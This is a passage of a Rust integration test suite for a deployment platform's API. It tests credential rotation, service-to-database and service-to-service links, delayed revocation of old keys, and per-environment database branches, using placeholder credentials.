    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    // Two services link it; `jobs`'s redeploys fail, so its old deployment stays live.
    let mut linked = Vec::new();
    for name in ["blog", "jobs"] {
        let (app, _) = image_service(&w, name, json!({"port": 80})).await;
        let app_id = app["id"].as_str().unwrap().to_string();
        call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
        let base = format!("/v1/apps/services/{app_id}/environments/production");
        call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "DATABASE_URL"}}))).await;
        let (_, r) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
        settled(&w, &app_id, "production", r["id"].as_str().unwrap()).await;
        linked.push((app_id, app, r["id"].as_str().unwrap().to_string()));
    }
    let jobs = linked[1].0.clone();
    call(&w.api, "PATCH", &format!("/v1/apps/services/{jobs}"), Some(json!({"run": {"health_path": "/healthz", "health_timeout_s": 1}}))).await;
    call(&w.api, "PATCH", &format!("/v1/apps/services/{jobs}/environments/production/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let old = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production/variables/values", linked[0].0), None).await.1["MYSQL_PASSWORD"].as_str().unwrap().to_string();
    let rotate = format!("/v1/apps/services/{id}/environments/production/template/rotate");
    let ran = || w.fake.commands_env.lock().clone();
    let before = ran().len();
    let (st, r) = call(&w.api, "POST", &rotate, None).await;
    // (A 202: jobs's redeploy failed, so not every one is live.)
    assert_eq!((st, &r["user"], &r["live"]), (StatusCode::ACCEPTED, &json!("app"), &json!(false)), "{r}");
    // The server took the new one first: a statement on mysql's stdin, the password only in its
    // environment.
    let (_, command, env) = ran()[before].clone();
    let new = env.iter().find(|(k, _)| k == "ROLL_PASSWORD").unwrap().1.clone();
    assert!(command.contains("RETAIN CURRENT PASSWORD") && !command.contains(&new) && new.len() == 32 && new != old, "{command}");
    // blog's redeploy carries it; jobs's failed and still runs the old one.
    let deps = r["deployments"].as_array().unwrap();
    let blog = deps.iter().find(|d| d["service"] == linked[0].0.as_str()).unwrap();
    assert_eq!(blog["status"], "active", "{r}");
    assert!(deps.iter().any(|d| d["service"] == jobs.as_str() && d["status"] == "failed"), "{r}");
    let (_, body) = visit_deployment(&w, &host(&linked[0].1["environments"][0]["url"]), blog["id"].as_str().unwrap()).await;
    assert_eq!(body["vars"]["DATABASE_URL"], format!("mysql://app:{new}@db.production.internal:3306/app"), "{body}");
    let (_, listed) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/variables"), None).await;
    assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == "MYSQL_PASSWORD" && x["sealed"] == true), "{listed}");
    // While jobs runs with the old one it stays, and a second rotation waits, naming it.
    for _ in 0..3 {
        w.apps.revoke_pass(code_sql::now_ms()).await;
    }
    assert_eq!(ran().len(), before + 1, "nothing revoked: {:?}", &ran()[before..]);
    let (st, e) = call(&w.api, "POST", &rotate, None).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("jobs"), "{e}");
    let first = db["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    let rollback = format!("/v1/apps/services/{id}/environments/production/deploys/{first}/rollback");
    // jobs deployed again: once nothing from before runs, the old password is discarded.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{jobs}/environments/production/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{jobs}/environments/production/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &jobs, "production", d["id"].as_str().unwrap()).await["status"], "active");
    for _ in 0..400 {
        if ran().len() > before + 1 {
            break;
        }
        w.apps.revoke_pass(code_sql::now_ms()).await;
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (_, command, _) = ran()[before + 1].clone();
    assert!(command.contains("DISCARD OLD PASSWORD"), "{command}");
    // Rolled back to its deployment from before the rotation, db keeps the password the server
    // takes now (links' next deploys carry it), and says so.
    let (st, rb) = call(&w.api, "POST", &rollback, Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{rb}");
    settled(&w, &id, "production", rb["id"].as_str().unwrap()).await;
    let (_, v) = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production/variables/values", linked[0].0), None).await;
    assert_eq!(v["MYSQL_PASSWORD"], new.as_str(), "the rollback kept the server's password: {v}");
    for (app_id, _, was) in &linked {
        assert!(!w.fake.instances(app_id).iter().any(|(_, d, _)| d == was), "revoked only once {app_id}'s old deployment stopped");
    }
    let (_, act) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(act.to_string().contains("template.rotated") && !act.to_string().contains(&new), "audited, never a value: {act}");
    // MongoDB and RabbitMQ hold one password per user: a second user like the first, dropped once
    // nothing from before runs.
    for (template, url) in [("mongodb", "MONGODB_URL"), ("rabbitmq", "AMQP_URL")] {
        let (_, t) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": format!("{template}-db"), "template": template }))).await;
        let tid = t["id"].as_str().unwrap().to_string();
        settled(&w, &tid, "production", t["environments"][0]["latest"]["id"].as_str().unwrap()).await;
        let (app, _) = image_service(&w, &format!("{template}-app"), json!({"port": 80})).await;
        let app_id = app["id"].as_str().unwrap().to_string();
        call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{tid}"), Some(json!({}))).await;
        call(&w.api, "PATCH", &format!("/v1/apps/services/{app_id}/environments/production/variables"), Some(json!({"set": {"FAKE_ECHO": url}}))).await;
        let before = ran().len();
        let (st, r) = call(&w.api, "POST", &format!("/v1/apps/services/{tid}/environments/production/template/rotate"), None).await;
        assert_eq!((st, &r["user"]), (StatusCode::OK, &json!("app_2")), "{r}");
        let grant = ran().into_iter().skip(before).find(|(_, _, e)| e.iter().any(|(k, v)| k == "ROLL_USER" && v == "app_2")).unwrap_or_else(|| panic!("{:?}", &ran()[before..]));
        let new = grant.2.iter().find(|(k, _)| k == "ROLL_PASSWORD").unwrap().1.clone();
        assert!(grant.2.contains(&("ROLL_OLD_USER".into(), "app".into())) && !grant.1.contains(&new), "{grant:?}");
        let (_, body) = visit_deployment(&w, &host(&app["environments"][0]["url"]), r["deployments"][0]["id"].as_str().unwrap()).await;
        assert!(body["vars"][url].as_str().unwrap().starts_with(&format!("{}://app_2:{new}@", if template == "mongodb" { "mongodb" } else { "amqp" })), "{body}");
        for _ in 0..400 {
            if ran().iter().skip(before).any(|(_, _, e)| e.contains(&("ROLL_DROP_USER".into(), "app".into()))) {
                break;
            }
            w.apps.revoke_pass(code_sql::now_ms()).await;
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        assert!(ran().iter().skip(before).any(|(_, _, e)| e.contains(&("ROLL_DROP_USER".into(), "app".into()))), "app dropped: {:?}", &ran()[before..]);
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_puts_its_variables_in_the_instances() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let links = format!("/v1/apps/services/{id}/links");
    let (st, l) = call(&w.api, "PUT", &format!("{links}/postgres/main"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["DATABASE_URL", "PGHOST", "PGPORT", "PGUSER", "PGPASSWORD", "PGDATABASE"])), "{l}");
    let (_, l) = call(&w.api, "PUT", &format!("{links}/postgres/orders"), Some(json!({"prefix": "ORDERS"}))).await;
    assert_eq!(l["vars"][0], "ORDERS_DATABASE_URL", "{l}");
    assert_eq!(l["vars"].as_array().map(Vec::len), Some(6), "{l}");
    assert_eq!(call(&w.api, "PUT", &format!("{links}/postgres/nope"), Some(json!({}))).await.0, StatusCode::BAD_REQUEST);
    // A preview (an ephemeral environment) gets no resource's production variables: roll
    // previews sets the branched ones itself.
    let pv = format!("/v1/apps/services/{id}/environments/pv-1");
    call(&w.api, "PUT", &pv, Some(json!({"ephemeral": true}))).await;
    let (_, v) = call(&w.api, "GET", &format!("{pv}/variables/values"), None).await;
    assert!(v.get("DATABASE_URL").is_none() && v.get("ORDERS_DATABASE_URL").is_none(), "{v}");
    let (_, v) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/variables/values"), None).await;
    assert!(v["DATABASE_URL"].is_string(), "{v}");
    call(&w.api, "DELETE", &pv, None).await;
    // A link that makes credentials of its own makes them once: setting it again keeps them.
    let (st, l) = call(&w.api, "PUT", &format!("{links}/search/logs"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["ELASTICSEARCH_URL", "ELASTICSEARCH_API_KEY"])), "{l}");
    let (_, l) = call(&w.api, "PUT", &format!("{links}/search/logs"), Some(json!({"prefix": "LOGS"}))).await;
    assert_eq!(l["vars"], json!(["LOGS_ELASTICSEARCH_URL", "LOGS_ELASTICSEARCH_API_KEY"]), "{l}");
    assert_eq!(*MINTED.lock(), [format!("link {id} key0")]);
    // Kept sealed: never in the database in the clear.
    let raw = [std::fs::read(w.apps.cfg.home.join("apps.db")).unwrap(), std::fs::read(w.apps.cfg.home.join("apps.db-wal")).unwrap_or_default()].concat();
    assert!(!raw.windows(11).any(|x| x == b"key0-secret"));
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "DATABASE_URL,ORDERS_DATABASE_URL,ORDERS_PGHOST,ORDERS_PGPASSWORD,ORDERS_PGDATABASE,LOGS_ELASTICSEARCH_API_KEY"}}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    let (st, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), r["id"].as_str().unwrap()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(body["vars"], json!({"DATABASE_URL": "postgres://app:pw@db.roll.test:5432/main", "ORDERS_DATABASE_URL": "postgres://app:pw@db.roll.test:5432/orders", "ORDERS_PGHOST": "db.roll.test", "ORDERS_PGPASSWORD": "pw", "ORDERS_PGDATABASE": "orders", "LOGS_ELASTICSEARCH_API_KEY": "key0-secret"}));
    // Each deploy has its linked resources made ready first (a database's owner role takes what
    // was made as the superuser); one that couldn't be is said in the deploy's log, and it deploys.
    let (_, dlog) = call(&w.api, "GET", &format!("{base}/deploys/{}/logs", r["id"].as_str().unwrap()), None).await;
    assert!(dlog.to_string().contains("postgres orders: its owner role couldn't take what was made as the superuser") && !dlog.to_string().contains("postgres main:"), "{dlog}");
    // The service's own URL in place of the link's: the link's parts go with it (they'd name
    // another database); the other link's stay.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"DATABASE_URL": "postgres://u:p@elsewhere:5432/x"}}))).await;
    let (_, v) = call(&w.api, "GET", &format!("{base}/variables/values"), None).await;
    assert!(v.get("PGHOST").is_none() && v.get("PGPASSWORD").is_none() && v["ORDERS_PGHOST"] == "db.roll.test", "{v}");
    // Unlinking revokes them, and so does deleting the service.
    assert_eq!(call(&w.api, "DELETE", &format!("{links}/search/logs"), None).await.0, StatusCode::NO_CONTENT);
    call(&w.api, "PUT", &format!("{links}/search/logs"), Some(json!({}))).await;
    // (Deleted, it's kept for a restore with its credentials; deleted again, they go.)
    for _ in 0..2 {
        assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await.0, StatusCode::NO_CONTENT);
    }
    assert_eq!(*MINTED.lock(), [format!("link {id} key0"), "unlink key0".into(), format!("link {id} key2"), "unlink key2".into()]);
    // Linked when it's made, the first deploy has them; a link that doesn't resolve makes nothing.
    let (st, made) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "worker", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80}, "links": [{"kind": "postgres", "ref": "main"}], "variables": {"FAKE_ECHO": "DATABASE_URL"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{made}");
    settled(&w, made["id"].as_str().unwrap(), "production", made["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (_, body) = visit(&w, &host(&made["environments"][0]["url"]), "/").await;
    assert_eq!(body["vars"]["DATABASE_URL"], "postgres://app:pw@db.roll.test:5432/main");
    let (st, _) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "broken", "source": {"kind": "image", "image": "nginx:1.27"}, "links": [{"kind": "postgres", "ref": "nope"}] }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert!(call(&w.api, "GET", "/v1/apps/services", None).await.1.as_array().unwrap().iter().all(|s| s["name"] != "broken"), "nothing was left behind");
    // Two requests making one link at once: one credential stays, the other is revoked.
    let (racer, _) = image_service(&w, "racer", json!({"port": 80})).await;
    let rid = racer["id"].as_str().unwrap().to_string();
    let path = format!("/v1/apps/services/{rid}/links/search/logs");
    let before = MINTED.lock().len();
    RACING.store(true, Ordering::SeqCst);
    let (a, b) = tokio::join!(call(&w.api, "PUT", &path, Some(json!({}))), call(&w.api, "PUT", &path, Some(json!({}))));
    RACING.store(false, Ordering::SeqCst);
    assert_eq!((a.0, b.0), (StatusCode::OK, StatusCode::OK));
    let log: Vec<String> = MINTED.lock()[before..].to_vec();
    assert_eq!(log.iter().filter(|l| l.starts_with("link ")).count(), 2, "{log:?}");
    assert_eq!(log.iter().filter(|l| l.starts_with("unlink ")).count(), 1, "the loser's goes: {log:?}");
    // Narrowed (roll search's keys: a SaaS's tenants' indices, read only): a new key made with
    // the options replaces the link's, and the old one is revoked; the same options again make
    // nothing; append takes exact names only; other kinds take none.
    assert_eq!(call(&w.api, "PUT", &path, Some(json!({"indices": ["tenant-*"], "access": "append"}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{rid}/links/postgres/main"), Some(json!({"indices": ["x"]}))).await.0, StatusCode::BAD_REQUEST);
    let before = MINTED.lock().len();
    let (st, l) = call(&w.api, "PUT", &path, Some(json!({"indices": ["tenant-*"], "access": "read"}))).await;
    assert_eq!((st, &l["indices"], &l["access"]), (StatusCode::OK, &json!(["tenant-*"]), &json!("read")), "{l}");
    assert_eq!(LINK_OPTIONS.lock().last(), Some(&json!({"names": ["tenant-*"], "permission": "read"})));
    let log: Vec<String> = MINTED.lock()[before..].to_vec();
    assert!(log.len() == 2 && log[0].starts_with("link ") && log[1].starts_with("unlink "), "a new key, the old revoked: {log:?}");
    assert_eq!(call(&w.api, "PUT", &path, Some(json!({"indices": ["tenant-*"], "access": "read"}))).await.0, StatusCode::OK);
    assert_eq!(MINTED.lock().len(), before + 2, "the same options make nothing");
    let listed = call(&w.api, "GET", &format!("/v1/apps/services/{rid}/links"), None).await.1;
    assert!(listed.as_array().unwrap().iter().any(|l| l["kind"] == "search" && l["access"] == "read" && l["indices"] == json!(["tenant-*"])), "{listed}");
    // Rotated (Heroku's pg:credentials:rotate): a new key, the environments redeployed with it,
    // the old one revoked only once nothing runs with it. A redeploy that fails keeps the old one.
    let key_of = |line: &str| line.rsplit(' ').next().unwrap().to_string();
    let old = key_of(MINTED.lock().iter().rev().find(|l| l.starts_with(&format!("link {rid} "))).unwrap());
    let revoked = |k: &str| MINTED.lock().contains(&format!("unlink {k}"));
    let rbase = format!("/v1/apps/services/{rid}/environments");
    call(&w.api, "PUT", &format!("{rbase}/staging"), Some(json!({}))).await;
    let (_, sd) = call(&w.api, "POST", &format!("{rbase}/staging/deploys"), Some(json!({}))).await;
    let staged = settled(&w, &rid, "staging", sd["id"].as_str().unwrap()).await;
    assert_eq!(staged["status"], "active", "{staged}");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{rid}"), Some(json!({"run": {"health_path": "/healthz", "health_timeout_s": 1}}))).await;
    call(&w.api, "PATCH", &format!("{rbase}/production/variables"), Some(json!({"set": {"FAKE_ECHO": "ELASTICSEARCH_API_KEY", "FAKE_UNHEALTHY": "1"}}))).await;
    let before = MINTED.lock().len();
    let (st, e) = call(&w.api, "POST", &format!("{path}/rotate"), Some(json!({"environment": "production"}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "{e}");
    assert!(e.to_string().contains("keeps its old credential"), "{e}");
    let tried = key_of(&MINTED.lock()[before]);
    let (_, v) = call(&w.api, "GET", &format!("{rbase}/production/variables/values"), None).await;
    assert_eq!(v["ELASTICSEARCH_API_KEY"], format!("{old}-secret"), "the old one is back: {v}");
    // The one that never went live is revoked; the old one, still in use, isn't.
    for _ in 0..400 {
        if revoked(&tried) {
            break;
        }
        w.apps.revoke_pass(code_sql::now_ms()).await;
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(revoked(&tried) && !revoked(&old), "{:?}", MINTED.lock());
    call(&w.api, "PATCH", &format!("{rbase}/production/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    let was = call(&w.api, "GET", &format!("{rbase}/production"), None).await.1["active"]["id"].as_str().unwrap().to_string();
    let (st, r) = call(&w.api, "POST", &format!("{path}/rotate"), Some(json!({"environment": "production"}))).await;
    assert_eq!((st, &r["live"], &r["waiting"]), (StatusCode::OK, &json!(true), &json!(["staging"])), "{r}");
    let new = key_of(MINTED.lock().iter().rev().find(|l| l.starts_with(&format!("link {rid} "))).unwrap());
    let dep = r["deployments"][0]["id"].as_str().unwrap();
    let (_, body) = visit_deployment(&w, &host(&racer["environments"][0]["url"]), dep).await;
    assert_eq!(body["vars"]["ELASTICSEARCH_API_KEY"], format!("{new}-secret"), "{body}");
    // Production's old instances drained, staging still runs with the old key: kept.
    for _ in 0..400 {
        if !w.fake.instances(&rid).iter().any(|(_, d, _)| *d == was) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    w.apps.revoke_pass(code_sql::now_ms()).await;
    assert!(!revoked(&old), "staging still runs with it");
    // Staging deployed again: nothing runs with it, and it goes, after the new one was made. Its
    // product fails 25 tries first: never given up, tried later and later (each pass here two
    // hours on), `revoking` meanwhile, and after an hour of it `link.revoke_failed`, once.
    *UNLINK_FAILS.lock() = Some((old.clone(), 25));
    let (_, sd) = call(&w.api, "POST", &format!("{rbase}/staging/redeploy"), Some(json!({}))).await;
    settled(&w, &rid, "staging", sd["id"].as_str().unwrap()).await;
    let fails_left = || UNLINK_FAILS.lock().as_ref().map_or(0, |(_, n)| *n);
    let mut at = code_sql::now_ms();
    for _ in 0..800 {
        if fails_left() == 0 {
            break;
        }
        w.apps.revoke_pass(at).await;
        if fails_left() < 25 {
            at += 2 * 3_600_000;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(fails_left() == 0 && !revoked(&old), "kept through 25 failures");
    // (The last pass was two hours back; half an hour after it isn't due: its wait is an hour.)
    w.apps.revoke_pass(at - 3 * 1_800_000).await;
    assert!(!revoked(&old), "not due yet: its wait doubled up to an hour");
    let rlinks = call(&w.api, "GET", &format!("/v1/apps/services/{rid}/links"), None).await.1;
    let search = |v: &Value| v.as_array().unwrap().iter().find(|l| l["kind"] == "search").cloned().unwrap();
    assert_eq!(search(&rlinks)["revoking"], 1, "{rlinks}");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let failing: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "link.revoke_failed" && e["service"] == rid.as_str()).collect();
    assert_eq!(failing.len(), 1, "once: {ev}");
    assert!(!failing[0].to_string().contains(&old) && !failing[0].to_string().contains("-secret"), "never the key: {}", failing[0]);
    w.apps.revoke_pass(at).await;
    assert!(revoked(&old), "{:?}", MINTED.lock());
    assert!(search(&call(&w.api, "GET", &format!("/v1/apps/services/{rid}/links"), None).await.1).get("revoking").is_none());
    let log = MINTED.lock().clone();
    let at = |l: String| log.iter().position(|x| *x == l);
    assert!(at(format!("unlink {old}")) > at(format!("link {rid} {new}")), "{log:?}");
    assert!(!revoked(&new));
    let (_, act) = call(&w.api, "GET", &format!("/v1/apps/services/{rid}/activity"), None).await;
    assert!(act.to_string().contains("link.rotated") && !act.to_string().contains("-secret"), "audited, never a value: {act}");
    // A Postgres link hands out the database's own role (a leaked DATABASE_URL): its password is
    // replaced at the database, where the old one stops working at once, so every environment
    // that uses it is redeployed with the new one, and the old one's sessions end once nothing
    // runs with it. Not while another service links it too, nor for one environment of several.
    call(&w.api, "PUT", &format!("/v1/apps/services/{rid}/links/postgres/main"), Some(json!({}))).await;
    // roll secrets asks which services hold it before rotating through one of them.
    assert_eq!(w.apps.services_linking("postgres", "main").await.unwrap().len(), 2);
    let (st, e) = call(&w.api, "POST", &format!("/v1/apps/services/{rid}/links/postgres/main/rotate"), None).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("also worker's"), "{e}");
    call(&w.api, "DELETE", &format!("/v1/apps/services/{rid}/links/postgres/main"), None).await;
    let orders = format!("/v1/apps/services/{rid}/links/postgres/orders");
    call(&w.api, "PUT", &orders, Some(json!({}))).await;
    call(&w.api, "PATCH", &format!("{rbase}/production/variables"), Some(json!({"set": {"FAKE_ECHO": "DATABASE_URL", "FAKE_UNHEALTHY": "1"}}))).await;
    let (st, e) = call(&w.api, "POST", &format!("{orders}/rotate"), Some(json!({"environment": "production"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("staging also run"), "{e}");
    let url = |pw: &str| format!("postgres://app:{pw}@db.roll.test:5432/orders");
    // Both redeploys fail: nothing went live with the new one, so the old one goes back (one
    // password: it would while nothing else runs with the new one).
    call(&w.api, "PATCH", &format!("{rbase}/staging/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let (st, e) = call(&w.api, "POST", &format!("{orders}/rotate"), None).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("works again"), "{e}");
    assert_eq!(call(&w.api, "GET", &format!("{rbase}/production/variables/values"), None).await.1["DATABASE_URL"], url("pw"), "the old one is back");
    for e in ["production", "staging"] {
        call(&w.api, "PATCH", &format!("{rbase}/{e}/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    }
    let was = call(&w.api, "GET", &format!("{rbase}/production"), None).await.1["active"]["id"].as_str().unwrap().to_string();
    let (st, r) = call(&w.api, "POST", &format!("{orders}/rotate"), None).await;
    assert_eq!((st, &r["live"], r["deployments"].as_array().map(Vec::len)), (StatusCode::OK, &json!(true), Some(2)), "{r}");
    let now = orders_pw();
    let dep = r["deployments"].as_array().unwrap().iter().find(|d| d["environment"] == "production").unwrap()["id"].as_str().unwrap().to_string();
    let (_, body) = visit_deployment(&w, &host(&racer["environments"][0]["url"]), &dep).await;
    assert_eq!(body["vars"]["DATABASE_URL"], url(&now), "{body}");
    // The failed try's password, and the old one, end their sessions once what ran with them is gone.
    for _ in 0..400 {
        if MINTED.lock().iter().filter(|l| l.starts_with("end ")).count() == 2 {
            break;
        }
        w.apps.revoke_pass(code_sql::now_ms()).await;
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let ended: Vec<String> = MINTED.lock().iter().filter(|l| l.starts_with("end ")).cloned().collect();
    assert!(ended.len() == 2 && ended.contains(&"end sessions:pw".to_string()) && !ended.contains(&format!("end sessions:{now}")), "{ended:?}");
    assert!(!w.fake.instances(&rid).iter().any(|(_, d, _)| *d == was), "ended only after its old instances drained");
    // Someone redeploys production while the rotation's own redeploys fail: theirs reads the new
    // one, so it stays (the old one back would leave it no new connection).
    call(&w.api, "PATCH", &format!("/v1/apps/services/{rid}"), Some(json!({"run": {"health_timeout_s": 2}}))).await;
    for e in ["production", "staging"] {
        call(&w.api, "PATCH", &format!("{rbase}/{e}/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    }
    let ids = |l: Value| l.as_array().unwrap().iter().filter_map(|d| d["id"].as_str().map(str::to_string)).collect::<Vec<_>>();
    let before = ids(call(&w.api, "GET", &format!("{rbase}/production/deploys"), None).await.1);
    let rotation = {
        let (api, orders) = (w.api.clone(), orders.clone());
        tokio::spawn(async move { call(&api, "POST", &format!("{orders}/rotate"), None).await })
    };
    for _ in 0..1000 {
        if ids(call(&w.api, "GET", &format!("{rbase}/production/deploys"), None).await.1).iter().any(|d| !before.contains(d)) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let (st, theirs) = call(&w.api, "POST", &format!("{rbase}/production/redeploy"), Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{theirs}");
    let (st, e) = rotation.await.unwrap();
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("new credential stays, as production runs with it"), "{e}");
    assert_ne!(orders_pw(), now, "not put back");
    for e in ["production", "staging"] {
        call(&w.api, "PATCH", &format!("{rbase}/{e}/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    }
    settled(&w, &rid, "production", theirs["id"].as_str().unwrap()).await;
    call(&w.api, "PATCH", &format!("/v1/apps/services/{rid}"), Some(json!({"run": {"health_timeout_s": 1}}))).await;
    call(&w.api, "DELETE", &orders, None).await;
    // A service link gives another web service's URLs, named for it: private on the project
    // network, public when it's public. Only another web service of the project links, and its
    // links go with it.
    let (pay, _) = image_service(&w, "pay", json!({"port": 3000})).await;
    let (worker, _) = image_service(&w, "jobs", json!({"type": "worker"})).await;
    let pid = pay["id"].as_str().unwrap().to_string();
    let links = format!("/v1/apps/services/{rid}/links");
    let (st, l) = call(&w.api, "PUT", &format!("{links}/service/{pid}"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["PAY_URL", "PAY_PUBLIC_URL"])), "{l}");
    assert_eq!(call(&w.api, "PUT", &format!("{links}/service/{rid}"), Some(json!({}))).await.0, StatusCode::BAD_REQUEST, "not itself");
    assert_eq!(call(&w.api, "POST", &format!("{links}/service/{pid}/rotate"), None).await.0, StatusCode::BAD_REQUEST, "nothing of its own to rotate");
    assert_eq!(call(&w.api, "PUT", &format!("{links}/service/{}", worker["id"].as_str().unwrap()), Some(json!({}))).await.0, StatusCode::BAD_REQUEST, "a worker has no URL");
    let base = format!("/v1/apps/services/{rid}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "PAY_URL,PAY_PUBLIC_URL"}}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &rid, "production", r["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&racer["environments"][0]["url"]), r["id"].as_str().unwrap()).await;
    assert_eq!(body["vars"]["PAY_URL"], "http://pay.production.internal:3000", "{body}");
    assert_eq!(body["vars"]["PAY_PUBLIC_URL"], pay["environments"][0]["url"], "{body}");
    let service_link = || async { call(&w.api, "GET", &links, None).await.1.as_array().unwrap().iter().find(|l| l["kind"] == "service").cloned() };
    // Private, it has no public URL to give.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{pid}"), Some(json!({"run": {"public": false}}))).await;
    assert_eq!(service_link().await.map(|l| l["vars"].clone()), Some(json!(["PAY_URL"])));
    for _ in 0..2 {
        assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{pid}"), None).await.0, StatusCode::NO_CONTENT);
    }
    assert_eq!(service_link().await, None, "gone with the service, for good");
}

/// An environment's own data (`data: "branch"`, Railway's environments' own databases): its
/// Postgres links reach a branch made for it, never production's database; production and
/// previews can't; deleting the environment deletes the branch. Roll secrets' links to a resource
/// the service links itself (its branch's) are left out there; links to anything else stay.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_environment_with_its_own_data_gets_a_branch_of_each_database() {
    struct Linked;
    #[async_trait]
    impl apps_control::integrations::SecretSource for Linked {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            let var = |name: &str, value: &str, kind: &str, r: &str| apps_control::integrations::SecretVar { folder: false, binding: None, name: name.into(), value: value.into(), link: Some((kind.into(), r.into())), sensitive: false, plain: false };
            Ok(vec![var("PG_URL", "postgres://app:pw@db.roll.test:5432/main", "postgres", "main"), var("BUCKET_URL", "s3://assets", "bucket", "assets")])
        }
        async fn may_reveal(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str, _: apps_control::integrations::Reveal<'_>) -> bool {
            true
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Linked)).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments");
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/postgres/main"), Some(json!({}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"data": "branch"}))).await.0, StatusCode::BAD_REQUEST, "production's is the database itself");
    let (st, e) = call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"data": "branch"}))).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert_eq!(e["data"], json!({"mode": "branch", "branches": [{"kind": "postgres", "ref": "main"}]}), "{e}");
    let (_, v) = call(&w.api, "GET", &format!("{base}/staging/variables/values"), None).await;
    let url = v["DATABASE_URL"].as_str().unwrap_or_default().to_string();
    assert!(url.starts_with("postgres://branch:own@db.roll.test:5432/main?branch=roll-apps-"), "its branch's own login: {v}");
    assert_eq!((v.get("PG_URL"), v["BUCKET_URL"].as_str()), (None, Some("s3://assets")), "{v}");
